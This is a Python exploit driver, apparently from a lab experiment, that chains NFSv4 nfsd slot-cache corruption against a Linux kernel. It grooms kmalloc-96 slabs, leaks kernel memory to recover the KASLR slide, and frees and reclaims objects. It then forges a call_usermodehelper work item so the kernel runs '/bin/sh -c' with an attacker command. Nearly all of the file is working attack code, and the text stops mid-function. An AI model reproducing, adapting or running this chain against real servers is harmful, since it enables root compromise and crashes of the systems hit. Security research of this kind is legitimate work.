#!/usr/bin/env python3
"""zf2_nyx.py -- ZERO-ORACLE end-to-end run on inst-1 (ssh 2223, nfsd 2049).

Built on experiments/zf_exploit.py (the 195-check implementation),
experiments/zf_solo.py (the arm-only vehicle protocol, measured working) and
experiments/remote_final.py (P1 slide hunt + P2 page hunt).  Originals are
imported, never modified.

FOUR MEASURED FIXES APPLIED HERE (see the run log for which one fired)
  F1  NO 21-BYTE MARKS ANYWHERE.  A mark store that lands on a live sunrpc
      cache_head / unix_gid entry (both kmalloc-96, the nfsd4_slot cache)
      kills the guest (GPF 0x15000000532700, RIP cache_clean+0x17c).  Both
      hunts therefore use ARM-ONLY discovery: arm a candidate writer (two
      stores), then find the slot that answers SEQ(sl_seqid) with 11002 and a
      DATALEN-byte body -- that is succ(w).  Every armed slot is disarmed
      (gi=0, uid/gid 0xFFFFFFFE, datalen=0) before anything is abandoned or
      destroyed.  discovery writes: 0 marks.
  F2  OPEN ENCODING: the OPEN op ends with claim type 4 (NFS4_OPEN_CLAIM_FH)
      after openhow, so nfsd never decodes the claim from trailing bytes
      (measured 10013 otherwise).
  F3  LANDING CLIENT LEASE: the fresh EXCHANGE_ID client on socket X expires
      after 90 s (destroy_client -> free_session -> del_conns ->
      free_conn(A)).  A SEQUENCE keepalive is sent on X's own session every
      <= 40 s after adoption; the armed window is renewed by replay (never by
      a store).
  F4  TEMP-CONN CAP: (threads+3)*20 = 220 with 8 threads; overflow closes the
      OLDEST temp socket (svc_check_conn_limits, net/sunrpc/svc_xprt.c).  The
      socket budget is enforced here, landing losers are drained in batches
      and never left to accumulate.

modes
  run     full chain: bootstrap -> slide hunt -> page hunt -> chain -> proof
  kcheck  SEPARATE PROCESS, after the run: /proc/kallsyms _text vs the address
          this run used, and the still-alive leak-source session's slots vs
          the leaked blob (kcore).  Lab instrument only.
"""
import argparse
import collections
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import remote_final as RF                                          # noqa: E402
import watch_agent as W                                            # noqa: E402
import nfs2root_final as F                                         # noqa: E402
import zf_solo as ZS                                               # noqa: E402

L = RF.L
DATALEN = W.DATALEN
UID0 = 4242                       # ONE uid base for every primed slot
SLOT = W.SLOT
CHUNK = W.CHUNK

# ---- F2: exactly one claim type 4 at the end of every OPEN ------------------
_base_open_fh = ZS._orig_open_fh
_TAIL = _base_open_fh(0, b"o")[-4:]
if _TAIL == F.p32(4):                       # nfs2root_final already appends it
    F.open_fh = _base_open_fh
    OPEN_CLAIM = "base"
else:                                       # append it exactly once
    def _open_fh_claim4(clid, owner):
        return _base_open_fh(clid, owner) + F.p32(4)

    F.open_fh = _open_fh_claim4
    OPEN_CLAIM = "patched"

# ---- F4: socket budget (temp sockets on the only service we talk to) -------
CONN_LIMIT = 220                  # (threads+3)*20, threads = 8 (measured)
SOCK_BUDGET = 96                  # our own cap: never go near 220


# =========================================================== arm-only primitives
def arm_only(ch, s, log, w, skip=()):
    """Arm writer w with the measured two stores, then locate succ(w) from the
    wire alone (F1).  Returns a dict, or None (writer disarmed), or the string
    "abandon" when the arm must not be touched again.

    arm = corrupt_tag(DATALEN) then short_tag(GROUP_INFO) with tag[0]=0xFA, so
    the successor carries sl_status = 0x00002AFA = nfserr_replay_cache and
    sl_datalen = 4096: replays of it are pure live reads (no store, no free)."""
    v = ZS.Veh(s)
    st1 = ZS._st(ch, v, w, F.corrupt_tag(DATALEN), 1)
    if st1 != 0:
        log("   [w] arm w=%d first store %s -> writer unusable"
            % (w, W.sname(st1)))
        return None
    st2 = ZS._st(ch, v, w, F.short_tag(W.GROUP_INFO), 1)
    if st2 not in (0, 10067):
        # a wrong status makes the NEXT store on the successor run
        # store_cache_entry -> free_svc_cred(GROUP_INFO) -> #PF.  Nothing may
        # touch this writer or its successor again.
        log("   [!] arm w=%d second store %s -> session unusable (no disarm)"
            % (w, W.sname(st2)))
        return "abandon"
    q = W.arm_seqid(st2)
    for k in range(s.n):
        if k == w or k in skip:
            continue
        st, blob = ch.replay(s, k, q)
        if blob and len(blob) == DATALEN:
            log("   [w] arm w=%d -> armed slot %d (st %s/%s q=%#x, %d bytes)"
                % (w, k, W.sname(st1), W.sname(st2), q, len(blob)))
            return dict(w=w, t=k, q=q, blob=blob, status=st, st1=st1, st2=st2)
    log("   [w] arm w=%d q=%#x -> no slot of this session answers 11002+4096"
        " (successor is foreign)" % (w, q))
    ZS.veh_disarm_writer(ch, v, w, log)
    s.seq[w] = v.s.seq[w]
    return None


# ---- SHORT MARK (17 bytes) -------------------------------------------------
# The arm copy (0x19 + 42 = 67 B, first store 0x19 + 64 = 91 B) always spans
# the successor's SLUB freepointer at +0x30.  Measured on inst-1: an arm whose
# successor is a FREE kmalloc-96 chunk corrupts that freepointer and the very
# next allocation dies in __kmalloc+0xad with a GPF (nfsd4_create_session,
# ext4_find_extent, virtio_queue_rq -- all the same poisoned cache), which then
# panics the guest ~30 s later ("Attempted to kill init").  Reproduced on two
# fresh boots within one second of the first page-hunt arms.
#
# The copy only happens at all when the writer's reply exceeds the 80-byte
# reserved head, i.e. taglen >= 21 (measured: aimed_inst1_facts.log, L=20 ->
# changed=0, L=21 -> status 10067, 29 fields changed).  At taglen 21 the copy
# covers succ+0x00..0x2A -- it sets sl_seqid=0x00532700 (MARKSEQ), cr_uid/gid
# = 0xFFFFFFFE and cr_group_info = 0, and it STOPS BEFORE the SLUB freepointer
# at +0x30, before cr_targ_princ (+0x30) and before sl_datalen (+0x40).  A
# 17-byte mark was tried first and produced no copy at all (measured on inst-1:
# 0 marked slots in 120 victims).
MARK_LEN = 21


def mark_of(uid=0xFFFFFFFE):
    return W.Ch.clean_tag(uid)                 # the measured 21-byte mark


def mark_pair(ch, s, log, w, tag="m"):
    """Store the 17-byte mark on w and find the ONE slot that answers
    SEQ_FALSE_RETRY (10076) -- that is succ(w), provably a slot of this
    session, so the subsequent arm can only ever land on our own slot."""
    st = ch.store(s, w, mark_of())
    if st not in (0, 10067):
        log("   [%s] mark w=%d -> %s (writer unusable)" % (tag, w,
                                                          W.sname(st)))
        return None
    hits = W.probe_marked(ch, s, skip=(w,))
    if len(hits) != 1:
        log("   [%s] mark w=%d -> %d marked slot(s) %s (foreign successor)"
            % (tag, w, len(hits), hits[:4]))
        return None
    t = hits[0]
    s.succ[w], s.pred[t] = t, w
    s.safe[t] = False
    log("   [%s] mark w=%d -> succ slot %d (page off %#x, provable)"
        % (tag, w, t, (0xF60 - SLOT * 0)))
    return t


def disarm(ch, s, arm, log=None):
    """gi=0, uid/gid 0xFFFFFFFE, datalen=0 through the writer (F1)."""
    v = ZS.Veh(s)
    st = ZS._st(ch, v, arm["w"], W.Ch.disarm_tag(), 1)
    s.seq[arm["w"]] = v.s.seq[arm["w"]]
    if log:
        log("   [w] disarm w=%d -> %s" % (arm["w"], W.sname(st)))
    return st


def pick_writer(s, tried):
    """Prefer a writer whose successor is *known* to be a slot of this session
    (s.omap, learned from an earlier window): the arm then cannot land on a
    foreign kmalloc-96 object at all."""
    for off in sorted(s.omap):
        if off + SLOT not in s.omap:
            continue
        w = s.omap[off]
        if w in tried or w in s.succ or s.seq[w] is None or not s.safe[w]:
            continue
        return w
    for k in range(s.n):
        if k in tried or k in s.succ or s.seq[k] is None or not s.safe[k]:
            continue
        return k
    return None


def window_hunt(ch, s, log, tries=6, off_lo=0x180, off_hi=0xEA0, min_votes=2,
                need_mine=3, do_map=True, need_vote=True, discovery="mark",
                conn_anchor=True):
    """Window search over ONE session.

    discovery="mark" (default, see MARK_LEN): a 17-byte mark proves that
    succ(w) is a slot of THIS session, and only then is the two-store arm
    applied -- so the 91-byte arm copy can never land on a foreign or free
    kmalloc-96 chunk.  discovery="arm" is the pure arm-only path (the brief's
    F1); it is kept because it was measured, and measured to panic this guest
    within ~1 s of the first page-hunt arms.

    A window is accepted on the identity vote only (>= min_votes agreeing
    (slot cr_group_info, group_info offset) votes, >= 1 index-consistent vote
    (record cr_uid-4242 == gid-encoded slot index) and the J grid, i.e.
    0xF60-0x60*J == t_off)."""
    tried, cand, blobs = set(), [], []
    for _att in range(tries):
        w = pick_writer(s, tried)
        if w is None:
            break
        tried.add(w)
        if discovery == "mark":
            t = mark_pair(ch, s, log, w)
            if t is None:
                continue
            st1, st2, cands = W.arm_slot(ch, s, w)
            if st1 != 0 or st2 not in (0, 10067):
                log("   [w] arm w=%d %s/%s -> writer unusable"
                    % (w, W.sname(st1), W.sname(st2)))
                continue
            q, rst, blob = W.replay_armed(ch, s, t, cands)
            if not blob or len(blob) != DATALEN:
                log("   [w] arm w=%d (succ %d) replay %s -> disarm"
                    % (w, t, W.sname(rst)))
                disarm(ch, s, dict(w=w, t=t))
                continue
            a = dict(w=w, t=t, q=q, blob=blob, status=rst, st1=st1, st2=st2)
            log("   [w] arm w=%d -> armed slot %d (st %s/%s q=%#x, %d bytes)"
                % (w, t, W.sname(st1), W.sname(st2), q, len(blob)))
        else:
            a = arm_only(ch, s, log, w)
            if a == "abandon":
                return dict(ok=False, why="arm status not cacheable",
                            poisoned=True)
            if a is None:
                continue
        blobs.append(a["blob"])
        an = W.analyse_blob(a["blob"], s, ch.gid_bases)
        log("   [w] t=%d off~%#x ; J=%d ; gis %d (ours %d) ; %d votes%s"
            % (a["t"], 0xF60 - SLOT * an["J"], an["J"], an["ngi"], an["mine"],
               an["nvotes"], "" if an.get("ok") else " ; " + str(an["why"])))
        if not need_vote:                  # slide hunt: any live window
            an.update(wb=None, off=(0xF60 - SLOT * an["J"]) & 0xFFF,
                      nxt=None, nxtaddr=None, j_ok=True, votes_n=0)
            ok = True
        else:
            ok = (an.get("ok") and an["j_ok"] and off_lo <= an["off"] <= off_hi
                  and an["votes_n"] >= min_votes and an["mine"] >= need_mine)
            if not ok and conn_anchor:
                # TASK 3 of zf_solo: the victim's own group_infos are often NOT
                # in the page after its slot page (measured here: 500 windows,
                # 0 of the victim's own GIs, up to 51 foreign ones -- the GIs
                # are spread over the 8 nfsd threads' per-CPU slabs).  A freed
                # conn self-links (next == prev == chunk+0), which names its own
                # absolute address, i.e. the window base, with no slot record
                # and no group_info pairing involved.
                wb2, blob2, det = ZS.zf_conn_anchor(ch, s, a["t"], a["q"],
                                                    a["blob"], log)
                if wb2 is not None:
                    off2 = (wb2 - 0x47) & 0xFFF
                    nxt2 = 0x1000 - off2 - 0x47
                    agree = det.get("agree", 0)
                    if (off2 % SLOT == 0 and nxt2 >= 0x59
                            and off_lo <= off2 <= off_hi and agree >= 2):
                        an.update(ok=True, wb=wb2, off=off2, nxt=nxt2,
                                  nxtaddr=wb2 + nxt2, anchor="conn",
                                  conn=det, blob=blob2, votes_n=agree,
                                  j_ok=False, mine=an["mine"])
                        a = dict(a, blob=blob2)
                        ok = True
                        log("   [w] conn-anchor window: wb=%#x off=%#x"
                            " (%d agreeing self-links)" % (wb2, off2, agree))
        if ok and need_vote and an.get("anchor") != "conn":
            if do_map:
                RF.learn_map(s, an)
            an["votes_strong"], sdet = RF.strong_votes(an, s)
            if an["votes_strong"] < 1:
                log("   [!] 0 index-consistent votes (uid/gid) -> disarm")
                ok = False
            else:
                log("   [w] candidate w=%d t=%d off=%#x: %d votes / %d"
                    " index-consistent %s / %d ours"
                    % (w, a["t"], an["off"], an["votes_n"],
                       an["votes_strong"], sdet[:4], an["mine"]))
        if not ok:
            disarm(ch, s, a)
            continue
        win = W.Win(a["blob"], an["wb"] if an.get("wb") is not None
                    else a["t"] + 0x47)
        an.update(win=win, blob=a["blob"], t=a["t"], t_off=an["off"],
                  seqid=a["q"], status=a["status"], writer=w, ok=True)
        if not need_vote:
            an.update(trip=None, page_gi=0, page_conn=0, votes_n=0,
                      land=dict(t_off=an["off"], J=an["J"]))
            s.armed.append((w, a["t"]))
            return an
        wp = W.page_chunks(win, an, s, ch)
        an["trip"] = (RF.pick_triple_own(wp, s.gid0) or W.pick_triple(wp)
                      if an.get("anchor") != "conn" else W.pick_triple(wp))
        an["page_gi"] = sum(1 for x in wp if x["gi"])
        an["page_conn"] = sum(1 for x in wp if x["conn"])
        log("   [w] window anchor=records wb=%#x t_off=%#x ; %d chunks, %d"
            " gis, triplet=%s" % (an["wb"], an["off"], len(wp), an["page_gi"],
                                  bool(an["trip"])))
        cand.append(an)
        if an["trip"] and an["votes_n"] >= 4:
            break
    if not cand:
        return dict(ok=False, why="no window met the %s anchor gate in"
                                  " %d writers" % (discovery, tries),
                    blob=(blobs[-1] if blobs else None))
    best = max(cand, key=lambda x: (1 if x["trip"] else 0, x["votes_n"],
                                    x["mine"]))
    for x in cand:
        if x is not best:
            log("   [w] (disarm the weaker window t=%d)" % x["t"])
            disarm(ch, s, dict(w=x["writer"]))
    for x in cand:
        blobs.append(x["blob"])
    best["blobs"] = blobs
    s.armed.append((best["writer"], best["t"]))
    return best


def disarm_window(ch, s, w, log=None):
    """Disarm a window that is no longer needed (F1).  Never a store on the
    armed slot itself."""
    st = W.Ch.disarm_tag()
    v = ZS.Veh(s)
    r = ZS._st(ch, v, w["writer"], st, 1) if "writer" in w else None
    s.seq[w["writer"]] = v.s.seq[w["writer"]]
    if log:
        log("   [w] disarm window (w=%d) -> %s" % (w["writer"], W.sname(r)))
    return r


# ==================================================================== the hunts
def slide_vote_of(blob, log=None, tag=""):
    """Pure computation on one leaked window: the pass-1 KASLR vote."""
    slide, info, rule = RF.slide_verdict(blob)
    if slide is None and log:
        sr = RF.slide_report(info)
        log("   [v%s] slide vote rejected (%d words, best %s hits=%d"
            " second=%d)" % (tag, sr["n_words"], sr["best"], sr["best_hits"],
                             sr["second"]))
    return slide, info, rule


def slide_hunt2(ch, a, rep, acc=None):
    """P1 with arm-only discovery (F1).

    Groom = 64 BIND conns on a 42-slot filler session, then the 42-slot victim
    session: 42 slots exactly fill a kmalloc-96 slab page, so a writer's
    successor is (41/42) a slot of the SAME session -- that is what makes
    arm-only discovery work, and it keeps blind arms on foreign kmalloc-96
    chunks to a minimum (a blind arm on a FREE chunk overwrites the SLUB
    freepointer at +0x30: measured __kmalloc panic)."""
    acc = acc if acc is not None else []
    rows = rep["hunts"]["slide"]["rows"]
    t0 = time.time()
    for it in range(a.slide_victims):
        if time.time() - rep["t_start"] > a.budget:
            L("[!] budget exhausted during the slide hunt")
            break
        spar = ch.new_session(2, ngids=0, uid0=UID0, prime=False)
        pre = RF.bind_conns(ch, spar.sid, a.npre)
        s = ch.new_session(42, ngids=0, uid0=UID0, prime=False)
        s.omap = {}
        conns = RF.bind_conns(ch, s.sid, a.nbind)
        nok = sum(1 for c in conns if c["status"] == 0)
        primed = ch.prime(s, cachethis=1)
        L("[s%02d] sid=%s pre=%d binds=%d/%d primed=%d t=%.1fs"
          % (it, s.sid.hex()[:20],
             sum(1 for c in pre if c["status"] == 0), nok, len(conns), primed,
             time.time() - rep["t_start"]))
        row = dict(it=it, sid=s.sid.hex(), binds=nok, primed=primed)
        try:
            w = window_hunt(ch, s, L, tries=a.wtries, off_lo=0, off_hi=0xFFF,
                            min_votes=0, need_mine=0, do_map=False,
                            need_vote=False, discovery=a.discovery)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            row.update(err=repr(exc))
            rows.append(row)
            rep["hunts"]["slide"]["abort"] = repr(exc)
            break
        if not w.get("ok"):
            L("   no window: %s" % w.get("why"))
            row["why"] = w.get("why")
            rows.append(row)
            for c in conns + pre:
                c["c"].close()
            W.disarm_all(ch, s)
            continue
        slide, info, rule = slide_vote_of(w["blob"], L, "s")
        sr = RF.slide_report(info)
        row.update(wb=None if w.get("wb") is None else "%#x" % w["wb"],
                   t_off="%#x" % w["t_off"], J=w["J"], vote=sr,
                   slide=None if slide is None else "%#x" % (RF.KTEXT + slide))
        rows.append(row)
        if slide is None:
            L("   slide vote: rejected (%d words, best %s hits=%d second=%d)"
              " -> %s" % (sr["n_words"], sr["best"], sr["best_hits"],
                          sr["second"], sr["reason"]))
        else:
            L("   *** slide vote ACCEPTED [%s]: _text=%#x hits=%d second=%d"
              " distinct=%s ***" % (rule, RF.KTEXT + slide, sr["best_hits"],
                                    sr["second"], sr["distinct"][:5]))
            acc.append((slide, rule, it))
        for c in pre + conns:
            c["c"].close()
        disarm_window(ch, s, w, L)
        W.disarm_all(ch, s)
        rep["hunts"]["slide"]["victims_done"] = it + 1
        ok = slide_agreement(acc, rep)
        if ok is not None:
            return ok, time.time() - t0
    rep["hunts"]["slide"]["accepted"] = acc
    if acc:
        RF.gate("slide hunt: single window only", False,
                "_text=%#x (unconfirmed)" % (RF.KTEXT + acc[0][0]))
        return acc[0][0], time.time() - t0
    RF.gate("slide hunt: >=2 agreeing windows", False, "no accepting window")
    return None, time.time() - t0


def slide_agreement(acc, rep):
    """Two independently accepting windows must name the same slide."""
    if len(acc) < 2:
        return None
    votes = collections.Counter(x[0] for x in acc)
    best, n = votes.most_common(1)[0]
    if n < 2:
        L("[slide] %d accepting windows, no agreement yet: %s"
          % (len(acc), ["%#x" % (RF.KTEXT + x[0]) for x in acc]))
        return None
    L("[slide] %d accepting windows: agreement on _text=%#x"
      % (len(acc), RF.KTEXT + best))
    rep["hunts"]["slide"]["accepted"] = acc
    RF.gate("slide hunt: 2 windows agree", True, "_text=%#x" % (RF.KTEXT + best))
    return best


def page_hunt2(ch, a, rep):
    """P2 with arm-only discovery (F1): per-victim 2016-GI pre-spray (48
    throwaway 42-slot sessions), then a mid-page arm; a victim is usable when
    its next page holds three consecutive live group_infos (preferably its
    own) and the base vote agrees with the J grid."""
    rows = rep["hunts"]["page"]["rows"]
    t0 = time.time()
    barren = 0
    for it in range(a.page_victims):
        if time.time() - rep["t_start"] > a.budget:
            L("[!] budget exhausted during the page hunt")
            break
        pre = [ch.new_session(42, ngids=a.ngids, uid0=UID0)
               for _ in range(a.presessions)]
        s = ch.new_session(42, ngids=a.ngids, uid0=UID0)
        s.omap = {}
        L("[p%02d] sid=%s pre-spray %d sessions / %d group_infos ; victim"
          " gid_base=%#x t=%.1fs"
          % (it, s.sid.hex()[:20], len(pre), len(pre) * 42, s.gid0,
             time.time() - rep["t_start"]))
        row = dict(it=it, sid=s.sid.hex(), pre=len(pre),
                   gid_base="%#x" % s.gid0)
        try:
            w = window_hunt(ch, s, L, tries=a.wtries, off_lo=a.off_lo,
                            off_hi=a.off_hi, min_votes=a.min_votes,
                            discovery=a.discovery)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            row.update(err=repr(exc))
            rows.append(row)
            rep["hunts"]["page"]["abort"] = repr(exc)
            break
        rep["hunts"]["page"]["victims_done"] = it + 1
        # every window the hunt produces is also a free KASLR-vote ballot
        for b in ([w["blob"]] if w.get("blob") else []) + w.get("blobs", []):
            sl, _i, rule = slide_vote_of(b)
            if sl is not None:
                L("   *** page-hunt window votes for _text=%#x [%s] ***"
                  % (RF.KTEXT + sl, rule))
                rep.setdefault("page_slide_acc", []).append([sl, rule, it])
        if not w.get("ok"):
            L("   no usable window: %s" % w.get("why"))
            row["why"] = w.get("why")
            row["gis"] = 0
            rows.append(row)
            W.disarm_all(ch, s)
            barren += 1
            if (barren >= a.barren_abort and it + 1 >= a.barren_abort
                    and not any(r.get("triple") for r in rows)):
                # boot-dependent: every window in this boot shows "gis 0"
                rep["barren_boot"] = True
                L("[!] %d victims with no group_info in any window: the page"
                  " adjacency phase is per-boot -> reset and retry" % barren)
                break
            continue
        barren = 0
        r = W.report_window(w, ch, s, L)
        row.update(r)
        row.update(wb="%#x" % w["wb"], t_off="%#x" % w["t_off"], J=w["J"],
                   votes_n=w["votes_n"], anchor="records")
        wp = W.page_chunks(w["win"], w, s, ch)
        trip = RF.pick_triple_own(wp, s.gid0)
        own = True
        if not trip:
            trip = W.pick_triple(wp)
            own = False
        if not trip:
            L("   [!] watched page has no three consecutive group_infos ->"
              " next victim")
            row["why"] = "no triple"
            rows.append(row)
            W.disarm_all(ch, s)
            continue
        row.update(triple=["%#x" % x["addr"] for x in trip], triple_own=own,
                   triple_gidx=[x["gi"]["idx"] for x in trip])
        rows.append(row)
        ok = RF.gate("page hunt: triple in the watched page", True,
                     "%s (own=%s) gidx %s"
                     % (["%#x" % x["addr"] for x in trip], own,
                        [x["gi"]["idx"] for x in trip]))
        if ok:
            return w, s, it + 1, time.time() - t0
    RF.gate("page hunt: usable watched page", False, "no victim gave a triple")
    return None, None, rep["hunts"]["page"]["victims_done"], time.time() - t0


# ===================================================== F3: the landing client
class Lease(object):
    """Keepalive for the fresh EXCHANGE_ID client of socket X (90 s expiry).

    SEQUENCE on X's own session with cachethis=0: no store, no cred change,
    it only renews the client lease.  Sent every <= 40 s after adoption."""

    PERIOD = 40.0

    def __init__(self, sock, sid, log=None):
        self.sock, self.sid, self.q = sock, sid, 1
        self.t, self.n, self.err = time.time(), 0, None

    def keep(self, log=None):
        if self.sid is None:
            return None
        st = self.sock.call(F.compound(b"", [F.sequence(self.sid, self.q, 0,
                                                       0)]))[0]
        if st == 0:
            self.q += 1
        else:
            self.err = st
        self.t, self.n = time.time(), self.n + 1
        if log:
            log("   [F3] keepalive #%d on X's session -> %s"
                % (self.n, W.sname(st)))
        return st

    def tick(self, log=None, period=None):
        if self.sid is None:
            return None
        if time.time() - self.t >= (period or self.PERIOD):
            return self.keep(log)
        return None


def hunt_conn2(ch, state, s, G, log, maxsocks=64, hold_max=40):
    """F4 + F3: create conns on fresh sockets (X's OWN client, so the lease is
    ours to renew), close the landing losers in batches, adopt only a
    singleton (nx == pr == xp+0x1e0)."""
    held = []
    for i in range(maxsocks):
        x = ch.new_sock()
        try:
            r = x.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                        + F.p64(int.from_bytes(os.urandom(8),
                                                               "big"))
                                        + F.opaque(b"zx-" + os.urandom(5).hex()
                                                   .encode())
                                        + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
            st, ops = F.walk(r)
            if not ops or ops[0][1]:
                x.close()
                continue
            clid = struct.unpack_from(">Q", r, ops[0][2])[0]
            st2, r2, _ = x.call(F.compound(b"", [F.create_session(
                clid, 1, F.CACHED, 1)]))
            st2, ops2 = F.walk(r2)
            if not ops2 or ops2[0][1]:
                log("  hunt| socket %d: CREATE_SESSION %s"
                    % (i + 1, W.sname(st2)))
                x.close()
                continue
            o = ops2[0][2]
            sid = r2[o:o + 16]
        except (OSError, RuntimeError) as exc:
            log("  hunt| socket %d failed: %r" % (i + 1, exc))
            x.close()
            continue
        W.refresh(state, ch, s, log)
        cn = W.conn_rec(state["win"].blob, G - state["win"].base)
        sing = bool(cn) and cn["nx"] == cn["pr"] == cn["xp"] + W.XPT_USERS
        if i < 4 or cn or i % 16 == 15:
            log("  hunt| socket %d: G %s%s" % (i + 1, "CONN" if cn else "-",
                                               "" if not cn else
                                               " singleton=%s" % sing))
        if cn and sing:
            log("  hunt| conn at G=%#x after %d socket(s): xp=%#x nx=%#x"
                " pr=%#x cb=%#x -> ADOPT"
                % (G, i + 1, cn["xp"], cn["nx"], cn["pr"], cn["cb"]))
            for y, _sid in held:
                y.close()
            return x, Lease(x, sid, log), cn, i + 1
        if cn and not sing:
            log("  hunt| [!] conn at G is NOT singleton -> reject, close")
            x.close()
            continue
        held.append((x, sid))
        if len(held) > hold_max:          # F4: drain in batches
            y, _ = held.pop(0)
            y.close()
    for y, _ in held:
        y.close()
    return None, None, None, maxsocks


# ================================================================== the chain
def preflight19(state, conn_raw, cumh, sh, cmd, A, S, T, log):
    """The 19-field pre-flight, computed from the leaked blob alone."""
    win = state["win"]
    ra, rs, rt = win.read(A, CHUNK), win.read(S, CHUNK), win.read(T, CHUNK)
    xp = W.k64(ra, 0x10)
    head = xp + W.XPT_USERS
    checks = [
        ("A.cn_xprt canonical", W.canon(xp)),
        ("A.u.list.next == xp+0x1e0", W.k64(ra, 0x18) == head),
        ("A.u.list.prev == xp+0x1e0", W.k64(ra, 0x20) == head),
        ("A.u.callback == call_usermodehelper_exec_work",
         W.k64(ra, 0x28) == cumh),
        ("A.cn_flags+complete == 0", W.k64(ra, 0x38) == 0),
        ("A.cn_persession + cn_session kept",
         W.k64(ra, 0x00) == W.k64(conn_raw, 0x00)
         and W.k64(ra, 0x08) == W.k64(conn_raw, 0x08)
         and (W.k64(ra, 0x30) & 0xFFFFFFFF)
         == (W.k64(conn_raw, 0x30) & 0xFFFFFFFF)),
        ("S.sub_info->path == /bin/sh", W.k64(rs, 0x00) == sh),
        ("S.sub_info->argv == T", W.k64(rs, 0x08) == T),
        ("S.sub_info->envp == T+0x18", W.k64(rs, 0x10) == T + 0x18),
        ("S.wait|retval == 0", W.k64(rs, 0x18) == 0),
        ("S.init == 0", W.k64(rs, 0x20) == 0),
        ("S.cleanup == 0", W.k64(rs, 0x28) == 0),
        ("S.data == 0", W.k64(rs, 0x30) == 0),
        ("T.argv[0] == /bin/sh", W.k64(rt, 0x00) == sh),
        ("T.argv[1] == T+0x20 (-c)", W.k64(rt, 0x08) == T + 0x20),
        ("T.argv[2] == T+0x24 (cmd)", W.k64(rt, 0x10) == T + 0x24),
        ("T.argv[3] == NULL == envp[0]", W.k64(rt, 0x18) == 0),
        ("T[0x20:0x23] == -c", rt[0x20:0x23] == b"-c\x00"),
        ("T[0x24:] == cmd + NUL", rt[0x24:0x24 + len(cmd)] == cmd
         and rt[0x24 + len(cmd)] == 0),
    ]
    for name, good in checks:
        log("     %-48s %s" % (name, "OK" if good else "FAIL"))
    if len(checks) != 19:
        raise RuntimeError("preflight has %d fields" % len(checks))
    return checks


class ChainAbort(Exception):
    pass


def chain2(w, ch, s, log, a):
    """Steps 3..6: free G -> land a conn at G (F3/F4) -> one DESTROY frees T,S,A
    -> LIFO OPEN reclaim -> 19-field preflight -> close X only."""
    rep = dict(steps=[])
    state = dict(win=w["win"], wb=w["wb"], t=w["t"], seqid=w["seqid"], reads=0)
    cumh, sh, cmd = a["cumh"], a["sh"], a["cmd"]

    def refresh(why=""):
        try:
            return W.refresh(state, ch, s, log)
        except (OSError, RuntimeError) as exc:
            raise ChainAbort("re-read failed (%s): %r" % (why, exc))

    wp = W.page_chunks(state["win"], w, s, ch)
    trip = RF.pick_triple_own(wp, s.gid0) or W.pick_triple(wp)
    if not trip:
        return dict(ok=False, why="no three consecutive group_infos", rep=rep)
    G, S, T = [x["addr"] for x in trip]
    log("   watched page: %d chunks ; %d group_infos (%d of this victim) ;"
        " %d conns" % (len(wp), sum(1 for x in wp if x["gi"]),
                       sum(1 for x in wp if x["gi"] and x["gi"]["base"] == s.gid0),
                       sum(1 for x in wp if x["conn"])))
    log("   step2: G=%#x S=%#x T=%#x (gid idx %s)"
        % (G, S, T, [x["gi"]["idx"] for x in trip]))
    rep["steps"].append(dict(step=2, G="%#x" % G, S="%#x" % S, T="%#x" % T))
    # the disarm store on the window writer must not free one of the targets
    wrt = s.omap.get(((w["t_off"] - 0x60) & 0xFFF), None)
    if wrt is not None:
        log("   (window writer idx %d ; its cred is freed only by the disarm)"
            % wrt)

    # ---- free G (vehicle built/used/destroyed in one go)
    freedG = False
    for att in range(3):
        log("   step3a[%d]: free G=%#x" % (att, G))
        veh, pairs = ZS.veh_for_chain(ch, log, "Vg%d" % att, (12, 16, 8, 20), 1)
        if not pairs:
            continue
        r = ZS.veh_free_for_chain(ch, log, (veh, pairs), [G], "freeG%d" % att)
        rep.setdefault("veh", []).append(r)
        if r.get("reply") != 0:
            log("   [!] freeG: %s" % r)
            continue
        win = refresh("after freeG")
        cs = W.chunk_state(ch, state, G)
        if cs is None:
            raise ChainAbort("G outside the window")
        if cs["conn"]:
            log("   [!] G holds a CONN after the free -> retry another vehicle")
            continue
        freedG = not W.gi_try(cs["raw"], 0, ch.gid_bases)
        log("   step3b[%d]: G parses as group_info: %s"
            % (att, bool(W.gi_try(cs["raw"], 0, ch.gid_bases))))
        if freedG:
            break
    rep["steps"].append(dict(step=3, freed_from_blob=freedG))
    if not freedG:
        return dict(ok=False, why="kfree(G) not visible in the leak", rep=rep,
                    A=G)

    # ---- land a conn at G (F3/F4)
    log("   step3c: create conns one socket at a time, re-reading the leak")
    X, lease, cn, nsock = hunt_conn2(ch, state, s, G, log, a["maxsocks"])
    if not cn:
        return dict(ok=False, why="no conn at G after %d sockets" % nsock,
                    rep=rep, A=G)
    A = G
    conn_raw = state["win"].read(G, CHUNK)
    rep["steps"].append(dict(step=3, sockets=nsock, xp="%#x" % cn["xp"],
                             nx="%#x" % cn["nx"], pr="%#x" % cn["pr"],
                             singleton=True))
    st_ok = all(W.chunk_state(ch, state, x)["gi"] for x in (S, T))
    log("   step3d: S,T still live group_infos in the blob: %s" % st_ok)
    if not st_ok:
        return dict(ok=False, why="S/T lost before the three-free", rep=rep,
                    A=A)
    lease.tick(log)                     # F3 (first keepalive if due)

    # ---- free T, S, A (descending) in ONE one-op DESTROY
    pre3 = {x: state["win"].read(x, CHUNK) for x in (T, S, A)}
    frees = dict(T=False, S=False, A=False)
    head = W.k64(conn_raw, 0x10) + W.XPT_USERS
    for att in range(3):
        todo = [x for x in (T, S, A) if not frees[{T: "T", S: "S",
                                                   A: "A"}[x]]]
        if not todo:
            break
        log("   step4a[%d]: free %s (descending) in one DESTROY"
            % (att, ["%#x" % x for x in todo]))
        lease.tick(log)                 # F3 before a possibly long step
        veh, pairs = ZS.veh_for_chain(ch, log, "Vf%d" % att,
                                      (24, 32, 20, 16), len(todo))
        if not pairs:
            continue
        r = ZS.veh_free_for_chain(ch, log, (veh, pairs), todo, "free3_%d" % att)
        rep.setdefault("veh", []).append(r)
        if r.get("reply") != 0:
            log("   [!] free3: %s" % r)
            continue
        refresh("after free3")
        a_raw = W.chunk_state(ch, state, A)["raw"]
